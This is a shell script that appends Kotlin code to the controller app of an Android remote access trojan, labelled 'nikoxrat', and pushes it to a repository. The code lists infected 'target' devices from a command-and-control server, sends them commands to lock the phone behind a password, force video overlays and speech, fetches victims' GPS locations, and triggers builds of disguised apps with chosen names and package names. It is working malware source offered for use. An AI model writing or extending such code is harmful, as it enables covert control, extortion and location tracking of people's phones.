cd ~/nikxcontrol
cat >> app/src/main/java/com/nikoxrat/control/MainActivity.kt << 'EOF'

    private fun showLockDialog() {
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 40, 50, 20) }
        val pw = EditText(this).apply { hint = "Password unlock" }
        ll.addView(pw)
        android.app.AlertDialog.Builder(this)
            .setTitle("LOCK HP").setView(ll)
            .setPositiveButton("PAYLOAD") { _, _ -> sendCmd(currentTarget(), "lock", "", mapOf("pass" to pw.text.toString())) }
            .setNegativeButton("Batal", null).show()
    }

    private fun showVideoDialog() {
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 40, 50, 20) }
        val u = EditText(this).apply { hint = "URL mp4" }
        ll.addView(u)
        android.app.AlertDialog.Builder(this)
            .setTitle("VIDEO OVERLAY ON").setView(ll)
            .setPositiveButton("PAYLOAD") { _, _ -> sendCmd(currentTarget(), "overlay_on", u.text.toString()) }
            .setNegativeButton("Batal", null).show()
    }

    private fun showTtsDialog() {
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 40, 50, 20) }
        val tx = EditText(this).apply { hint = "Teks TTS" }
        ll.addView(tx)
        android.app.AlertDialog.Builder(this)
            .setTitle("SUARA TTS").setView(ll)
            .setPositiveButton("PAYLOAD") { _, _ -> sendCmd(currentTarget(), "tts", tx.text.toString()) }
            .setNegativeButton("Batal", null).show()
    }

    private fun showAutoModDialog() {
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 40, 50, 20) }
        val name = EditText(this).apply { hint = "Nama Aplikasi" }
        val url = EditText(this).apply { hint = "WebView URL" }
        val pkg = EditText(this).apply { hint = "Package Name" }
        ll.addView(name); ll.addView(url); ll.addView(pkg)
        android.app.AlertDialog.Builder(this)
            .setTitle("AUTO MODIFIKASI").setView(ll)
            .setPositiveButton("PAYLOAD (BUILD)") { _, _ -> triggerBuild(name.text.toString(), url.text.toString(), pkg.text.toString()) }
            .setNegativeButton("Batal", null).show()
    }

    private fun currentTarget(): String {
        val item = targetSpinner.selectedItem?.toString() ?: return ""
        return item.substringBefore(" · ").trim()
    }

    private fun loadDevices() {
        val body = FormBody.Builder().add("act", "devices").add("key", Cfg.RAT_KEY).build()
        val req = Request.Builder().url(Cfg.C2_URL).post(body).build()
        Thread {
            try {
                val resp = client.newCall(req).execute().body?.string() ?: return@Thread
                val arr = JSONObject(resp).optJSONArray("devices") ?: return@Thread
                val items = mutableListOf<String>()
                devices.clear()
                for (i in 0 until arr.length()) {
                    val d = arr.getJSONObject(i)
                    devices.add(d)
                    items.add("${d.optString("id")} · ${d.optString("name")} ${if (d.optBoolean("online")) "🟢" else "🔴"}")
                }
                runOnUiThread { targetSpinner.adapter = ArrayAdapter(this, android.R.layout.simple_spinner_dropdown_item, items) }
            } catch (_: Exception) {}
        }.start()
    }

    private fun sendCmd(target: String, type: String, payload: String, extra: Map<String, String> = emptyMap()) {
        if (target.isEmpty()) { toast("Pilih target dulu"); return }
        val b = FormBody.Builder()
            .add("act", "send_cmd").add("key", Cfg.RAT_KEY)
            .add("target", target).add("type", type).add("payload", payload)
        extra.forEach { (k, v) -> b.add(k, v) }
        val req = Request.Builder().url(Cfg.C2_URL).post(b.build()).build()
        Thread {
            try {
                val r = client.newCall(req).execute().body?.string()
                runOnUiThread { toast(if (r?.contains("\"ok\":true") == true) "Terkirim" else "Gagal: $r") }
            } catch (e: Exception) { runOnUiThread { toast("Err: ${e.message}") } }
        }.start()
    }

    private fun fetchGps(target: String) {
        val body = FormBody.Builder().add("act", "devices").add("key", Cfg.RAT_KEY).build()
        val req = Request.Builder().url(Cfg.C2_URL).post(body).build()
        Thread {
            try {
                val resp = client.newCall(req).execute().body?.string() ?: return@Thread
                val arr = JSONObject(resp).optJSONArray("devices")
                var found: JSONObject? = null
                for (i in 0 until (arr?.length() ?: 0)) {
                    val d = arr!!.getJSONObject(i)
                    if (d.optString("id") == target) { found = d; break }
                }
                val gps = found?.optJSONObject("gps")
                runOnUiThread {
                    if (gps != null) {
                        val lat = gps.optString("lat"); val lon = gps.optString("lon")
                        toast("📍 $lat, $lon")
                        startActivity(Intent(Intent.ACTION_VIEW, Uri.parse("https://maps.google.com/?q=$lat,$lon")))
                    } else toast("Belum ada GPS")
                }
            } catch (e: Exception) { runOnUiThread { toast("Err: ${e.message}") } }
        }.start()
    }

    private fun triggerBuild(name: String, url: String, pkg: String) {
        val b = FormBody.Builder()
            .add("name", name).add("url", url).add("pkg", pkg)
            .add("target", currentTarget()).add("icon_b64", "")
            .add("key", Cfg.RAT_KEY)
        val req = Request.Builder().url(Cfg.BUILD_URL).post(b.build()).build()
        Thread {
            try {
                val r = client.newCall(req).execute().body?.string()
                runOnUiThread { toast(if (r?.contains("\"ok\":true") == true) "Build dimulai, cek GitHub Actions" else "Gagal: $r") }
            } catch (e: Exception) { runOnUiThread { toast("Err: ${e.message}") } }
        }.start()
    }

    private fun toast(msg: String) { Toast.makeText(this, msg, Toast.LENGTH_LONG).show() }
}
EOF

git add .
git commit -m "login + dashboard kartu ala screenshot" || echo "no changes"
git push -u origin main
echo "== DONE =="
